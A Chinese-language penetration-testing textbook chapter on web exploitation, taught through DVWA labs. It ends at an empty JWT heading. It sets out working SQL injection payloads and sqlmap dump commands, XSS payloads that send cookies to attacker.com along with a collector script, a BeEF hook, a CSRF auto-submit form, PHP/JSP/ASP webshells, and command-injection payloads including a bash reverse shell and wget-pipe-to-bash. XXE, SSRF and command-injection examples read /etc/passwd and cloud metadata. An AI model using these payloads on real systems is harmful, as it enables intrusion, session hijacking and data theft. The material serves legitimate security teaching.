# 第3章：Web 漏洞分析与利用

## 本章概述

Web 漏洞是渗透测试中最常见的攻击面。据统计，约 70% 的渗透测试工作与 Web 应用安全相关。本章是整个渗透测试学习路线中**最核心、最重要**的章节，涵盖 OWASP Top 10 中大部分漏洞类型的原理、检测和利用方法。

本章解决的问题是：**当你面对一个 Web 应用时，如何系统性地发现和利用其中的安全漏洞？**

作为项目驱动学习者，你需要明白：本章学习的每一种漏洞类型，都是在实际渗透测试中会真实遇到的。SQL 注入可以让你读取数据库，XSS 可以劫持用户会话，文件上传可以获取服务器权限。这些不是"书本知识"，而是"实战技能"。

本章与前后章节的关系：第三章是第二章（信息收集）的自然延伸——你收集到目标的技术栈和入口点后，本章教你如何分析这些入口点的安全性。同时，第三章也是第四章（内网渗透）的基础——很多情况下，获得 Web 服务器权限是进入内网的第一步。

## 本章学习目标

1. **深入理解 SQL 注入漏洞**，能够手动发现和利用 UNION、Boolean、Time-based 注入，并使用 Sqlmap 自动化
2. **掌握 XSS 漏洞的三种类型**（反射型、存储型、DOM 型），能够利用 BeEF 框架进行浏览器攻击
3. **理解 CSRF 与身份认证漏洞**，能够测试会话管理和权限控制缺陷
4. **掌握文件上传与命令注入漏洞**，能够绕过常见防护上传 WebShell
5. **理解 SSRF、XXE、JWT 安全等业务逻辑漏洞**，能够分析复杂的业务逻辑缺陷
6. **完成项目实战**，能够对 DVWA/Juice Shop 等靶场进行完整的漏洞挖掘

---

## 3.1 SQL 注入

### 本节目标与意义

SQL 注入（SQL Injection，简称 Sqli）是 Web 安全中**最经典、最危害、也最容易被误解**的漏洞类型之一。它之所以危害极大，是因为一旦注入成功，攻击者可以：
- 读取数据库中的所有数据（用户密码、信用卡信息、商业机密）
- 修改数据库内容（篡改数据、添加管理员账户）
- 在某些情况下，执行操作系统命令

但 SQL 注入也是**最容易被误判**的漏洞——很多开发者以为"用了 ORM 框架就不会有 SQL 注入"，实际上二次注入、ORM 注入仍然存在。

本节的目标是让你从"会用手工注入"到"理解 SQL 注入的本质"，掌握 UNION 注入、Boolean 注入、Time-based 注入等多种注入手法，并能够使用 Sqlmap 进行自动化测试。

### 核心知识讲解

#### 3.1.1 SQL 注入原理

**什么是 SQL 注入？**

SQL 注入之所以发生，是因为**开发者将用户输入直接拼接到 SQL 查询语句中**，而没有进行充分的验证和转义。

**【例题】最经典的 SQL 注入**

假设某网站的登录查询是这样的：

```sql
SELECT * FROM users WHERE username = '$username' AND password = '$password'
```

正常用户输入：
- 用户名：`admin`
- 密码：`password123`

实际执行的 SQL：

```sql
SELECT * FROM users WHERE username = 'admin' AND password = 'password123'
```

攻击者输入：
- 用户名：`admin' --`
- 密码：任意（如 `anything`）

实际执行的 SQL：

```sql
SELECT * FROM users WHERE username = 'admin' --' AND password = 'anything'
```

`--` 是 SQL 的注释符，后面的内容被忽略。查询变成了：

```sql
SELECT * FROM users WHERE username = 'admin'
```

攻击者成功绕过了密码验证，以 admin 用户身份登录！

**SQL 注入的本质：**

SQL 注入的本质是**注入的字符串被解析为 SQL 代码**，而非数据。

```
输入：      正常数据      OR      恶意构造的 SQL 代码
           ↓              ↓              ↓
SQL 语句：  SELECT ... WHERE id = 5      SELECT ... WHERE id = 5 OR 1=1
                              ↑
                        这里发生了语义转变
```

#### 3.1.2 SQL 注入的分类

**按注入位置分类：**

| 类型 | 说明 | 示例 |
|------|------|------|
| 带内注入 | 可直接看到查询结果 | UNION 注入、错误注入 |
| 推理注入 | 无法看到结果，通过逻辑推断 | Boolean 注入、Time-based 注入 |
| 带外注入 | 通过其他渠道获取数据 | DNS 通道、HTTP 通道 |

**按数据库特性分类：**

| 类型 | 说明 | 数据库 |
|------|------|--------|
| UNION 注入 | 使用 UNION 拼接查询 | MySQL、PostgreSQL、Oracle |
| 错误注入 | 利用数据库错误信息 | MySQL、SQL Server |
| 堆叠注入 | 执行多条 SQL 语句 | MySQL（需支持 multi_query） |
| 二次注入 | 先存储后执行 | 所有数据库 |
| 盲注 | 无回显，推理判断 | 所有数据库 |

#### 3.1.3 UNION 注入

**UNION 注入的原理：**

UNION 操作符用于合并两个 SELECT 的结果集。要求：两个 SELECT 的列数相同、对应列数据类型相同。

```
原查询：SELECT name, price FROM products WHERE id = 1
注入后：SELECT name, price FROM products WHERE id = 1 UNION SELECT username, password FROM users--
```

**UNION 注入的步骤：**

1. **判断注入点**：在参数后添加 `'` 或 `"`，观察是否报错
2. **判断列数**：使用 `ORDER BY n` 直到报错，找到列数
3. **确定回显点**：使用 `UNION SELECT null, null, ...` 确定哪些列会回显
4. **提取数据**：用 `UNION SELECT` 替换回显点，提取数据库信息

**【例题】UNION 注入实战**

DVWA 的 SQL Injection 靶场（Low 级别），URL 是 `http://192.168.1.101/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit#`

解：

**第一步：确认注入点**

```
# 正常请求
http://192.168.1.101/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit
# 结果：返回用户 ID=1 的信息

# 添加单引号
http://192.168.1.101/DVWA/vulnerabilities/sqli/?id=1'&Submit=Submit
# 结果：SQL 语法错误 → 确认存在注入点
```

**第二步：确定列数**

```
# 使用 ORDER BY
?id=1' ORDER BY 1--    # 正常
?id=1' ORDER BY 2--    # 正常
?id=1' ORDER BY 3--    # 正常
?id=1' ORDER BY 4--    # 报错 → 列数为 3
```

**第三步：确定回显点**

```
?id=-1' UNION SELECT 1,2,3-- 
# 使用 -1（不存在）使原查询无结果，UNION 结果就是 SELECT 1,2,3 的结果
# 假设页面回显了数字 2 和 3，说明第 2、3 列是回显点
```

**第四步：提取数据**

```
# 获取当前数据库名
?id=-1' UNION SELECT 1,database(),3--

# 获取所有数据库
?id=-1' UNION SELECT 1,schema_name,3 FROM information_schema.schemata--

# 获取当前数据库的所有表
?id=-1' UNION SELECT 1,table_name,3 FROM information_schema.tables WHERE table_schema='dvwa'--

# 获取 users 表的所有列
?id=-1' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users' AND table_schema='dvwa'--

# 获取用户名和密码
?id=-1' UNION SELECT 1,user,password FROM users--
```

#### 3.1.4 Boolean 注入（布尔盲注）

**适用场景：**

当页面没有回显 SQL 查询结果（没有错误信息，没有 UNION 回显），但页面内容会根据查询结果真假而变化时，使用 Boolean 注入。

**原理：**

```
正常查询：页面返回 "User ID exists in the database"
查询失败：页面返回 "User ID is MISSING from the database"

注入：' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a'--
如果猜对：页面显示 "User ID exists"
如果猜错：页面显示 "User ID is MISSING"
```

通过二分法猜测，可以逐字符提取数据。

**【例题】Boolean 注入实战**

某靶场 URL：`http://target.com/view?id=1`，返回用户信息，但无 SQL 错误回显。使用 Boolean 注入提取 admin 的密码。

解：

**第一步：判断注入点**

```
?id=1' AND 1=1--     # 返回正常
?id=1' AND 1=2--     # 返回空结果 → 确认注入点
```

**第二步：判断数据长度**

```
# 猜测密码长度为 32 位
?id=1' AND (SELECT LENGTH(password) FROM users WHERE username='admin')=32--
# 如果页面返回正常，说明密码长度是 32
```

**第三步：逐字符提取**

```python
# Python 伪代码
password = ""
for i in range(1, 33):
    for c in range(32, 127):  # 可打印 ASCII 范围
        char = chr(c)
        # 使用二分法加速
        mid = (32 + 127) // 2
        if c < mid:
            payload = f"' AND (SELECT SUBSTRING(password,{i},1) FROM users WHERE username='admin')<'{char}'--"
        else:
            payload = f"' AND (SELECT SUBSTRING(password,{i},1) FROM users WHERE username='admin')>='{char}'--"
        # 发送请求，判断返回结果
```

#### 3.1.5 Time-based 注入（时间盲注）

**适用场景：**

当页面无论查询真假都返回相同内容，且无法推断真假时，使用 Time-based 注入。通过数据库的延时函数（如 `SLEEP()`）判断条件真假。

**原理：**

```
正常：' AND SLEEP(0)--           # 立即返回
异常：' AND SLEEP(5)--           # 延迟 5 秒返回

注入：' AND (SELECT IF((SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a', SLEEP(5), 0))--
如果猜对：延迟 5 秒
如果猜错：立即返回
```

**【例题】Time-based 注入实战**

```sql
# MySQL 时间盲注
' AND (SELECT IF(SUBSTRING(password,1,1)='a', SLEEP(5), 0) FROM users WHERE username='admin')--

# PostgreSQL 时间盲注
' AND (SELECT CASE WHEN SUBSTRING(password,1,1)='a' THEN PG_SLEEP(5) ELSE 0 END)--

# SQL Server 时间盲注
'; IF (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a' WAITFOR DELAY '0:0:5'--
```

#### 3.1.6 Sqlmap 自动化注入

Sqlmap 是最强大的 SQL 注入自动化工具，支持检测和利用所有类型的 SQL 注入。

**基础用法：**

```bash
# 1. 检测注入点
sqlmap -u "http://target.com/view?id=1"

# 2. 列出所有数据库
sqlmap -u "http://target.com/view?id=1" --dbs

# 3. 列出指定数据库的所有表
sqlmap -u "http://target.com/view?id=1" -D dvwa --tables

# 4. 列出指定表的所有列
sqlmap -u "http://target.com/view?id=1" -D dvwa -T users --columns

# 5. 导出数据
sqlmap -u "http://target.com/view?id=1" -D dvwa -T users -C user,password --dump
```

**进阶参数：**

```bash
# 6. 指定注入技术（默认全部尝试）
sqlmap -u "http://target.com/view?id=1" --technique=U    # 只试 UNION
sqlmap -u "http://target.com/view?id=1" --technique=B    # 只试 Boolean

# 7. 绕过 WAF（使用混淆）
sqlmap -u "http://target.com/view?id=1" --tamper=space2comment

# 8. 抓取 HTTP 请求文件进行测试（Burp Suite 导出的请求）
sqlmap -r request.txt

# 9. 指定 Google 代理（从搜索引擎获取测试 URL）
sqlmap -g "inurl:php?id="

# 10. 交互式 shell
sqlmap -u "http://target.com/view?id=1" --os-shell
```

**常用 Tamper 脚本：**

| 脚本 | 作用 | 适用场景 |
|------|------|----------|
| `space2comment` | 空格替换为 `/**/` | 空格被过滤 |
| `between` | 比较运算符替换为 `BETWEEN` | `>` `<` 被过滤 |
| `equaltolike` | `=` 替换为 `LIKE` | `=` 被过滤 |
| `charencode` | URL 编码 | 某些字符被过滤 |
| `randomcase` | 随机大小写 | 过滤了特定大小写关键词 |

### 本节练习

**练习 3.1.1：DVWA SQL Injection 实战**

在 DVWA 靶场（Low 难度）中完成以下任务：
1. 找到注入点，确认注入类型
2. 使用 ORDER BY 确定列数
3. 使用 UNION 注入获取数据库名、用户名和密码哈希

**参考答案：**
```bash
# 1. 确认注入点
# 访问 http://192.168.1.101/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit
# 添加 ' 后观察报错

# 2. 确定列数
# ?id=1' ORDER BY 3-- 成功，?id=1' ORDER BY 4-- 失败 → 列数为 3

# 3. 确定回显点
# ?id=-1' UNION SELECT 1,2,3--

# 4. 获取数据
# ?id=-1' UNION SELECT 1,user,password FROM users--
```

**练习 3.1.2：Sqlmap 实战**

使用 Sqlmap 对 DVWA 进行自动化 SQL 注入测试，获取所有用户数据。

**参考答案：**
```bash
# 1. 检测注入
sqlmap -u "http://192.168.1.101/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit" --cookie="security=low; PHPSESSID=xxx"

# 2. 获取数据库
sqlmap -u "http://192.168.1.101/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit" --cookie="security=low; PHPSESSID=xxx" --dbs

# 3. 获取表
sqlmap -u "http://192.168.1.101/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit" --cookie="security=low; PHPSESSID=xxx" -D dvwa --tables

# 4. 导出数据
sqlmap -u "http://192.168.1.101/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit" --cookie="security=low; PHPSESSID=xxx" -D dvwa -T users -C user,password --dump
```

### 延伸阅读

1. **Sqlmap 官方文档**（https://sqlmap.org/）- 最权威的 Sqlmap 参考
2. **PortSwigger Academy SQL Injection** - 交互式 SQL 注入学习平台
3. **SQL Injection Cheat Sheet**（https://portswigger.net/web-security/sql-injection）- 详细的注入语法参考

---

## 3.2 跨站脚本（XSS）

### 本节目标与意义

XSS（Cross-Site Scripting，跨站脚本）是最常见的 Web 漏洞之一，与 SQL 注入的"攻击数据库"不同，XSS 的核心是**攻击其他用户**。

XSS 的危害包括：
- 窃取用户 Cookie/Session（会话劫持）
- 劫持用户浏览器（恶意操作）
- 钓鱼攻击（伪造登录框）
- 蠕虫传播（在社交网站上自我复制）

本节的目标是让你掌握三种 XSS 类型（反射型、存储型、DOM 型）的原理、检测和利用，以及 **BeEF（Browser Exploitation Framework）** 浏览器攻击框架的使用。

### 核心知识讲解

#### 3.2.1 XSS 的原理

XSS 的本质是**将恶意脚本注入到网页中，当其他用户访问该网页时，恶意脚本在其浏览器中执行**。

```
攻击者 → 在网页中注入 <script>alert('XSS')</script> →
受害者访问该网页 → 浏览器执行恶意脚本 →
攻击者通过脚本窃取 Cookie/重定向/修改页面
```

**XSS 攻击成功的前提：**

1. Web 应用将用户输入未经适当过滤直接输出到 HTML 中
2. 受害者的浏览器会解析 HTML 中的脚本标签并执行

**三种 XSS 类型对比：**

| 类型 | 触发方式 | 存储位置 | 危害程度 |
|------|----------|----------|----------|
| 反射型 | URL 参数中携带 | 不存储，立即反射 | 低（需诱导点击） |
| 存储型 | 输入被存储在数据库 | 持久存储 | 高（自动影响所有访问者） |
| DOM 型 | 客户端 JS 处理 URL | 不存储，DOM 操作触发 | 中（取决于 JS 代码） |

#### 3.2.2 反射型 XSS

**原理：**

反射型 XSS 的恶意脚本通过 URL 参数传入，服务端立即"反射"回响应，浏览器执行脚本。

```
URL: https://target.com/search?q=<script>alert(document.cookie)</script>
服务器：将 q 参数值直接输出到 HTML 页面中
浏览器：解析到 <script> 标签，执行恶意脚本
```

**常见场景：**

- 搜索框（`https://target.com/search?q=...`）
- 错误消息（`https://target.com/error?msg=...`）
- 任何将输入"反射"回页面的地方

**【例题】反射型 XSS 检测**

在 DVWA 反射型 XSS 靶场中，URL 是 `http://192.168.1.101/DVWA/vulnerabilities/xss_r/?name=test&Submit=Submit`

解：

**第一步：简单测试**

```
?name=<script>alert('XSS')</script>
```

如果页面弹出 alert 对话框，说明存在 XSS 漏洞。

**第二步：绕过过滤（如果存在）**

常见过滤及绕过：
- 过滤 `<script>`：尝试大小写混合 `<ScRiPt>alert(1)</script>`
- 过滤 `<script>`：尝试事件处理器 `<img src=x onerror=alert(1)>`
- 过滤双引号：尝试单引号 `onclick='alert(1)'`

**第三步：窃取 Cookie**

```javascript
// 构造恶意 URL
?name=<script>document.location='http://attacker.com/steal?cookie='+document.cookie</script>

// 攻击者服务器端（steal.php）
<?php
$cookie = $_GET['cookie'];
file_put_contents('cookies.txt', $cookie . "\n", FILE_APPEND);
?>
```

#### 3.2.3 存储型 XSS

**原理：**

存储型 XSS 的恶意脚本被服务器存储在数据库/文件中，当其他用户访问包含该数据的页面时，脚本自动执行。

```
攻击者 → 提交恶意脚本（存储在数据库）→
受害者访问页面 → 服务器从数据库读取数据并输出到页面 →
浏览器执行恶意脚本
```

**常见场景：**

- 评论区/留言板
- 用户资料/签名档
- 论坛帖子
- 私信内容

**危害：**
- 所有访问该页面的用户都会被攻击
- 可以在管理员访问后台时窃取后台 Session
- 可以传播 XSS 蠕虫

**【例题】存储型 XSS 攻击链**

场景：某社交网站存在存储型 XSS 漏洞，攻击者想要窃取访问受害者页面的管理员的 Session。

解：

**第一步：发现注入点**

在某可输入框（个人简介）中提交：

```html
<script>alert(document.cookie)</script>
```

如果页面弹出 alert，说明存在存储型 XSS。

**第二步：构造窃取脚本**

```html
<script>
document.write('<img src="http://attacker.com/log?cookie=' + document.cookie + '&url=' + location.href + '">');
</script>
```

**第三步：等待管理员**

当管理员访问攻击者的个人主页时，脚本自动执行，Cookie 被发送到攻击者服务器。

#### 3.2.4 DOM 型 XSS

**原理：**

DOM 型 XSS 不经过服务端，完全在客户端 JavaScript 处理 URL 参数时触发。

```javascript
// 存在 DOM 型 XSS 的代码
var pos = document.URL.indexOf("name=") + 5;
var name = document.URL.substring(pos, document.URL.length);
document.write("Welcome " + name);
```

攻击 URL：`http://target.com/welcome.html?name=<script>alert('XSS')</script>`

浏览器解析 HTML 时，`<script>` 标签被写入 `document.write()`，然后被浏览器解析执行。

**检测 DOM 型 XSS：**

DOM 型 XSS 需要分析前端 JavaScript 代码，无法通过服务端响应判断。

```javascript
// 使用浏览器开发者工具，分析以下 JavaScript 模式：
document.URL
location.href
location.search
innerHTML
document.write()
eval()
setTimeout/setInterval
```

#### 3.2.5 BeEF 浏览器攻击框架

BeEF（Browser Exploitation Framework）是专注于浏览器劫持的攻击框架，通过 XSS 漏洞控制受害者的浏览器。

**BeEF 的核心功能：**

- **按键记录**：记录受害者在浏览器中的所有键盘输入
- **网络探测**：探测内网 IP 段和存活主机
- **浏览器重定向**：将受害者重定向到钓鱼网站
- **弹出伪造登录框**：窃取用户名密码
- **持久化控制**：即使关闭标签页也能保持控制（通过弹出窗口）

**BeEF 使用流程：**

```bash
# 1. 启动 BeEF
sudo beef-xss

# 2. 访问管理界面
# http://127.0.0.1:3000/panel/ui/panel
# 默认账号：beef/beef

# 3. 构造 XSS 钩子（BeEF hook）
<script src="http://attacker.com:3000/hook.js"></script>

# 4. 在 BeEF 控制面板中查看在线浏览器
# 5. 向受害者的浏览器发送攻击命令
```

**BeEF 常用模块：**

| 模块 | 功能 |
|------|------|
| `Get Cookie` | 获取浏览器 Cookie |
| `Keylogger` | 按键记录器 |
| `Pretty Theft` | 弹出伪造登录框 |
| `Man in the Browser` | 拦截和修改浏览器请求 |
| `Network` | 内网探测 |
| `Replace Content` | 修改页面内容 |

### 本节练习

**练习 3.2.1：DVWA XSS 实战**

在 DVWA 靶场中完成以下任务：

1. 反射型 XSS：构造 URL，当受害者点击时弹出其 Cookie
2. 存储型 XSS：在留言板中注入 BeEF 钩子
3. DOM 型 XSS：分析 URL 参数如何被 JavaScript 处理

**参考答案：**

```html
<!-- 反射型 XSS -->
?name=<script>document.location='http://attacker.com/steal?c='+document.cookie</script>

<!-- 存储型 XSS -->
<!-- 在任意输入框中 -->
<script src="http://attacker.com:3000/hook.js"></script>

<!-- DOM 型 XSS -->
<!-- 某些 DVWA 版本存在 DOM 型 XSS，URL 参数直接被 eval() 或 innerHTML 处理 -->
```

### 延伸阅读

1. **PortSwigger Academy XSS** - 交互式 XSS 学习平台
2. **BeEF 官方文档**（https://beefproject.com/）- BeEF 使用指南
3. **XSS Filter Evasion Cheat Sheet**（https://cheatsheetseries.owasp.org/）- XSS 绕过语法参考

---

## 3.3 CSRF 与身份认证漏洞

### 本节目标与意义

CSRF（Cross-Site Request Forgery，跨站请求伪造）和身份认证漏洞是 Web 应用中最容易被忽视但危害极大的安全问题。

CSRF 的本质是"利用用户的身份，在用户不知情的情况下执行操作"。身份认证漏洞则是"认证机制本身存在缺陷，攻击者可以绕过登录"。

本节的目标是让你理解会话管理的原理、CSRF 攻击的机制，以及如何测试身份认证和会话管理的安全缺陷。

### 核心知识讲解

#### 3.3.1 会话管理基础

**什么是会话（Session）？**

HTTP 协议是无状态的，服务端需要一种机制来识别"这是同一个用户的请求"，这就是会话。

```
用户登录 → 服务端创建 Session（存储用户信息）→ 返回 Session ID →
后续请求带上 Session ID → 服务端识别用户身份
```

**Session ID 的传递方式：**

1. **Cookie**（最常见）：`Set-Cookie: PHPSESSID=abc123`
2. **URL 参数**：`http://target.com/dashboard?sid=abc123`
3. **隐藏表单字段**：`<input type="hidden" name="sid" value="abc123">`

**Session 的生命周期：**

```
创建 → 活跃（有效期内被使用）→ 过期（超时或登出）
```

**会话管理的安全问题：**

- Session ID 暴露在 URL 中 → 被日志记录、Referer 泄露
- Session ID 不更新 → 会话固定攻击
- Session 超时未清理 → Session 劫持风险
- Session ID 可预测 → 被暴力猜测

#### 3.3.2 CSRF 攻击原理

**CSRF 的核心：**

攻击者构造一个恶意页面，诱使受害者在已登录目标网站的状态下访问，从而利用受害者的身份执行操作。

```
受害者登录 target.com，获取 Session
↓                                        攻击者构造恶意页面
受害者访问 evil.com ←——————————————— 包含自动提交的表单（POST）
       ↓                                          ↓
       ↓                                    表单自动提交到 target.com
       ↓                                    （携带受害者的 Session）
       ↓                                          ↓
       ←——————————————————————————————————————————— target.com 执行操作
                                              （转账/修改密码等）
```

**CSRF 攻击的条件：**

1. 受害者在目标网站已登录
2. 目标网站接受某种操作（如转账、修改密码）且无足够验证
3. 攻击者能预测该操作的请求参数

**【例题】CSRF 攻击实战**

DVWA CSRF 靶场，目标是修改管理员密码。

解：

**第一步：正常修改密码流程分析**

在 DVWA 中，修改密码的请求大概是：

```
POST /DVWA/vulnerabilities/csrf/?password_current=old&password_new=new&password_conf=new&Change=Change
```

**第二步：构造恶意页面**

```html
<html>
<body>
<form action="http://192.168.1.101/DVWA/vulnerabilities/csrf/" method="POST">
<input type="hidden" name="password_current" value="password" />
<input type="hidden" name="password_new" value="hacked" />
<input type="hidden" name="password_conf" value="hacked" />
<input type="hidden" name="Change" value="Change" />
</form>
<script>document.forms[0].submit();</script>
</body>
</html>
```

当受害者访问该页面时，密码会被自动修改为 `hacked`。

**第三步：防御措施**

- 检查 Referer 头
- 使用 CSRF Token（最有效）

#### 3.3.3 身份认证漏洞

**弱密码策略：**

很多应用允许设置极简单的密码（如 "123456"），攻击者可以通过暴力破解或社工字典轻易破解。

**暴力破解防护不足：**

- 无账号锁定机制
- 无验证码
- 无请求频率限制

**Session 相关漏洞：**

| 漏洞类型 | 说明 | 测试方法 |
|----------|------|----------|
| Session 固定 | 攻击者指定 Session ID，受害者登录后攻击者也知道该 ID | 使用固定 Session ID 登录，观察是否改变 |
| Session 预测 | Session ID 可被猜测 | 分析 Session ID 的生成规律 |
| Session 泄露 | Session ID 在 URL、Referer、日志中泄露 | 检查 URL 和响应头 |

**【例题】测试暴力破解防护**

使用 Burp Suite 的 Intruder 模块对 DVWA 登录页面进行暴力破解。

解：

**第一步：捕获登录请求**

在 Burp Suite 中，登录 DVWA，捕获请求：

```
POST /DVWA/login.php
username=admin&password=password&Login=Login
```

**第二步：设置 Intruder**

1. 清除所有标记
2. 标记 `password` 参数为变量
3. 设置 Payload（密码字典）

**第三步：启动攻击**

观察响应长度或状态码，成功的登录通常会有不同的响应（如302重定向）。

**常见绕过验证码的方法：**

1. 验证码不刷新（同一验证码多次使用）
2. 验证码校验后才生成（可绕过）
3. 验证码藏在 Cookie 或 hidden 字段中
4. 验证码太简单（4 位数字可暴力破解）

### 本节练习

**练习 3.3.1：DVWA CSRF 实战**

完成 DVWA CSRF 靶场，要求：
1. 理解 CSRF 攻击原理
2. 使用 Burp Suite 生成 CSRF POC
3. 提出防御建议

**参考答案：**
```bash
# 在 Burp Suite 中，右键请求 → "Generate CSRF PoC"
# 修改 HTML 中的密码为任意值
# 保存为 csrf.html，诱导受害者访问
```

**练习 3.3.2：Burp Suite 暴力破解**

使用 Burp Suite Intruder 对 DVWA 登录页面进行暴力破解，破解 admin 账户的密码。

**参考答案：**
```bash
# 1. 捕获登录请求，发送到 Intruder
# 2. 标记 password 参数
# 3. 设置 Passwords 字典（如 rockyou.txt）
# 4. 启动攻击，根据响应长度区分成功/失败
```

### 延伸阅读

1. **PortSwigger CSRF** - CSRF 原理和防御
2. **OWASP Testing Guide** - 身份认证测试章节

---

## 3.4 文件上传与命令注入

### 本节目标与意义

文件上传和命令注入是获取服务器权限的"快捷通道"。如果 Web 应用存在文件上传漏洞且没有充分验证，攻击者可以上传 WebShell（网页后门），直接获得服务器的命令执行权限。

本节的目标是让你理解文件上传漏洞的原理、常见防护及绕过方法，以及 OS 命令注入的利用方式。

### 核心知识讲解

#### 3.4.1 文件上传漏洞原理

**为什么会存在文件上传漏洞？**

很多 Web 应用需要用户上传文件（头像、文档、附件），但如果服务器没有正确验证上传文件的类型、内容、大小，攻击者可以上传恶意文件（WebShell）并执行。

**WebShell 是什么？**

WebShell 是一种运行在 Web 服务器上的命令执行工具，通常是一句话木马：

```php
# PHP 一句话木马
<?php @eval($_POST['cmd']); ?>

# JSP 一句话木马
<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>

# ASP 一句话木马
<% eval request("cmd") %>
```

攻击者上传 WebShell 后，可以通过 POST 请求执行任意命令。

**【例题】文件上传漏洞利用**

DVWA File Upload 靶场。

解：

**第一步：上传正常文件**

上传一个正常的图片文件，观察上传路径。

**第二步：构造恶意文件**

```php
<?php
if(isset($_POST['cmd'])) {
    echo "<pre>";
    system($_POST['cmd']);
    echo "</pre>";
}
?>
```

保存为 `shell.php`。

**第三步：上传 WebShell**

上传 `shell.php`，如果成功，会返回文件路径，如 `/DVWA/hackable/uploads/shell.php`

**第四步：执行命令**

```
POST /DVWA/hackable/uploads/shell.php
cmd=whoami
```

服务器会执行 `whoami` 并返回结果。

#### 3.4.2 文件上传绕过技术

**常见防护及绕过：**

| 防护措施 | 绕过方法 |
|----------|----------|
| 前端 JS 验证 | 禁用 JS 或 Burp Suite 拦截修改 |
| 文件扩展名验证 | 大小写、双写、绕过（如 `shell.php%00.jpg`） |
| MIME 类型验证 | Burp Suite 修改 Content-Type |
| 文件内容验证 | 在文件头添加图片标识（如 GIF89a） |
| 文件名重写 | 利用竞争条件或解析漏洞 |

**绕过示例：**

```php
// 1. 绕过扩展名验证
shell.php
shell.phtml
shell.php3
shell.php.jpg (利用 00 截断)
shell.php%00.jpg (00 截断)
s hel l.php (空格)

shell.php.
shell.php::DATA (Windows)

# 2. 绕过 MIME 验证（Burp Suite 修改 Content-Type）
Content-Type: image/jpeg  // 改为 image/jpeg

# 3. 绕过文件内容验证
GIF89a
<?php system($_POST['cmd']); ?>
```

#### 3.4.3 OS 命令注入

**原理：**

当 Web 应用调用系统命令时，如果用户输入被直接拼接到命令中，攻击者可以注入额外的命令。

```php
// 存在命令注入的代码
$target = $_GET['target'];
system("ping -c 4 $target");

// 正常输入：target=127.0.0.1
// 命令：ping -c 4 127.0.0.1

// 恶意输入：target=127.0.0.1; cat /etc/passwd
// 命令：ping -c 4 127.0.0.1; cat /etc/passwd
```

**命令连接符：**

| 连接符 | 说明 | 示例 |
|--------|------|------|
| `;` | 执行多条命令（不管前面是否成功） | `cmd1; cmd2` |
| `&` | 后台执行，不等前一个完成 | `cmd1 & cmd2` |
| `&&` | 前一个成功才执行后一个 | `cmd1 && cmd2` |
| `\|` | 管道，前一个的输出作为后一个的输入 | `cmd1 \| cmd2` |
| `\|\|` | 前一个失败才执行后一个 | `cmd1 \|\| cmd2` |

**【例题】DVWA 命令注入**

DVWA Command Injection 靶场，URL 参数可能是 `target`。

解：

**第一步：简单测试**

```
?target=127.0.0.1
```

**第二步：确认注入点**

```
?target=127.0.0.1; whoami
```

如果返回当前用户，说明存在命令注入。

**第三步：获取 Shell**

```bash
# 方法 1：反弹 Shell
?target=127.0.0.1; bash -i >& /dev/tcp/attacker.com/4444 0>&1

# 方法 2：下载并执行
?target=127.0.0.1; wget http://attacker.com/shell.sh | bash

# 方法 3：写入 WebShell
?target=127.0.0.1; echo '<?php system($_POST["cmd"]); ?>' > /var/www/html/shell.php
```

### 本节练习

**练习 3.4.1：DVWA 文件上传实战**

在 DVWA File Upload 靶场中：
1. 使用 PHP 一句话木马上传 WebShell
2. 使用 Burp Suite 绕过前端的 MIME 验证
3. 使用中国菜刀或 AntSword 连接 WebShell

**参考答案：**
```bash
# 1. 准备好 shell.php
# 2. 在 Burp Suite 中拦截上传请求
# 3. 修改 Content-Type 为 image/jpeg
# 4. 上传成功，访问 /DVWA/hackable/uploads/shell.php
# 5. 使用 AntSword 连接
```

**练习 3.4.2：DVWA 命令注入实战**

在 DVWA Command Injection 靶场中，获取服务器的系统权限。

**参考答案：**
```bash
# 1. 确认注入点
?target=127.0.0.1; id

# 2. 查看可写目录
?target=127.0.0.1; ls -la /var/www/html

# 3. 写入 WebShell
?target=127.0.0.1; echo '<?php system($_GET["cmd"]); ?>' > /var/www/html/cmd.php

# 4. 访问 WebShell
# http://192.168.1.101/DVWA/cmd.php?cmd=whoami
```

### 延伸阅读

1. **AntSword**（https://github.com/AntSwordProject/）- 开源 WebShell 管理工具
2. **DVWA 官方文档** - 各模块的详细说明

---

## 3.5 SSRF、XXE、JSON Web Token 安全

### 本节目标与意义

SSRF、XXE 和 JWT 安全漏洞属于"业务逻辑层面的复杂漏洞"，它们不像 SQL 注入、XSS 那样有通用的检测方法，需要结合具体业务场景分析。

本节的目标是让你理解这三种漏洞的原理和基本利用方法。

### 核心知识讲解

#### 3.5.1 SSRF（服务端请求伪造）

**原理：**

SSRF 发生在 Web 应用向其他服务器发起请求时，如果攻击者能控制请求的目标地址，就可以让服务器访问任意资源。

```
正常流程：用户 → Web 服务器 → 内部数据库
攻击流程：攻击者 → Web 服务器（SSRF） → 访问内部服务/云元数据
```

**常见场景：**

- 图片加载功能（`url=http://example.com/image.jpg`）
- 网页预览功能
- API 请求转发

**【例题】SSRF 攻击**

某应用提供图片预览功能：`/preview?url=http://target.com/private.jpg`

解：

**读取本地文件（file:// 协议）：**

```
/preview?url=file:///etc/passwd
```

**扫描内网：**

```
/preview?url=http://192.168.1.1:80
/preview?url=http://192.168.1.2:22
```

**读取云元数据（AWS）：**

```
/preview?url=http://169.254.169.254/latest/meta-data/
```

#### 3.5.2 XXE（XML 外部实体注入）

**原理：**

当 Web 应用解析 XML 时，如果允许引用外部实体，攻击者可以读取任意文件或执行 SSRF 攻击。

```xml
<!-- 恶意 XML -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>
```

**【例题】XXE 攻击**

在允许 XML 解析的 API 中，提交：

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>
```

如果服务器回显了 `/etc/passwd` 的内容，说明存在 XXE 漏洞。

#### 3.5.3 JWT 安全

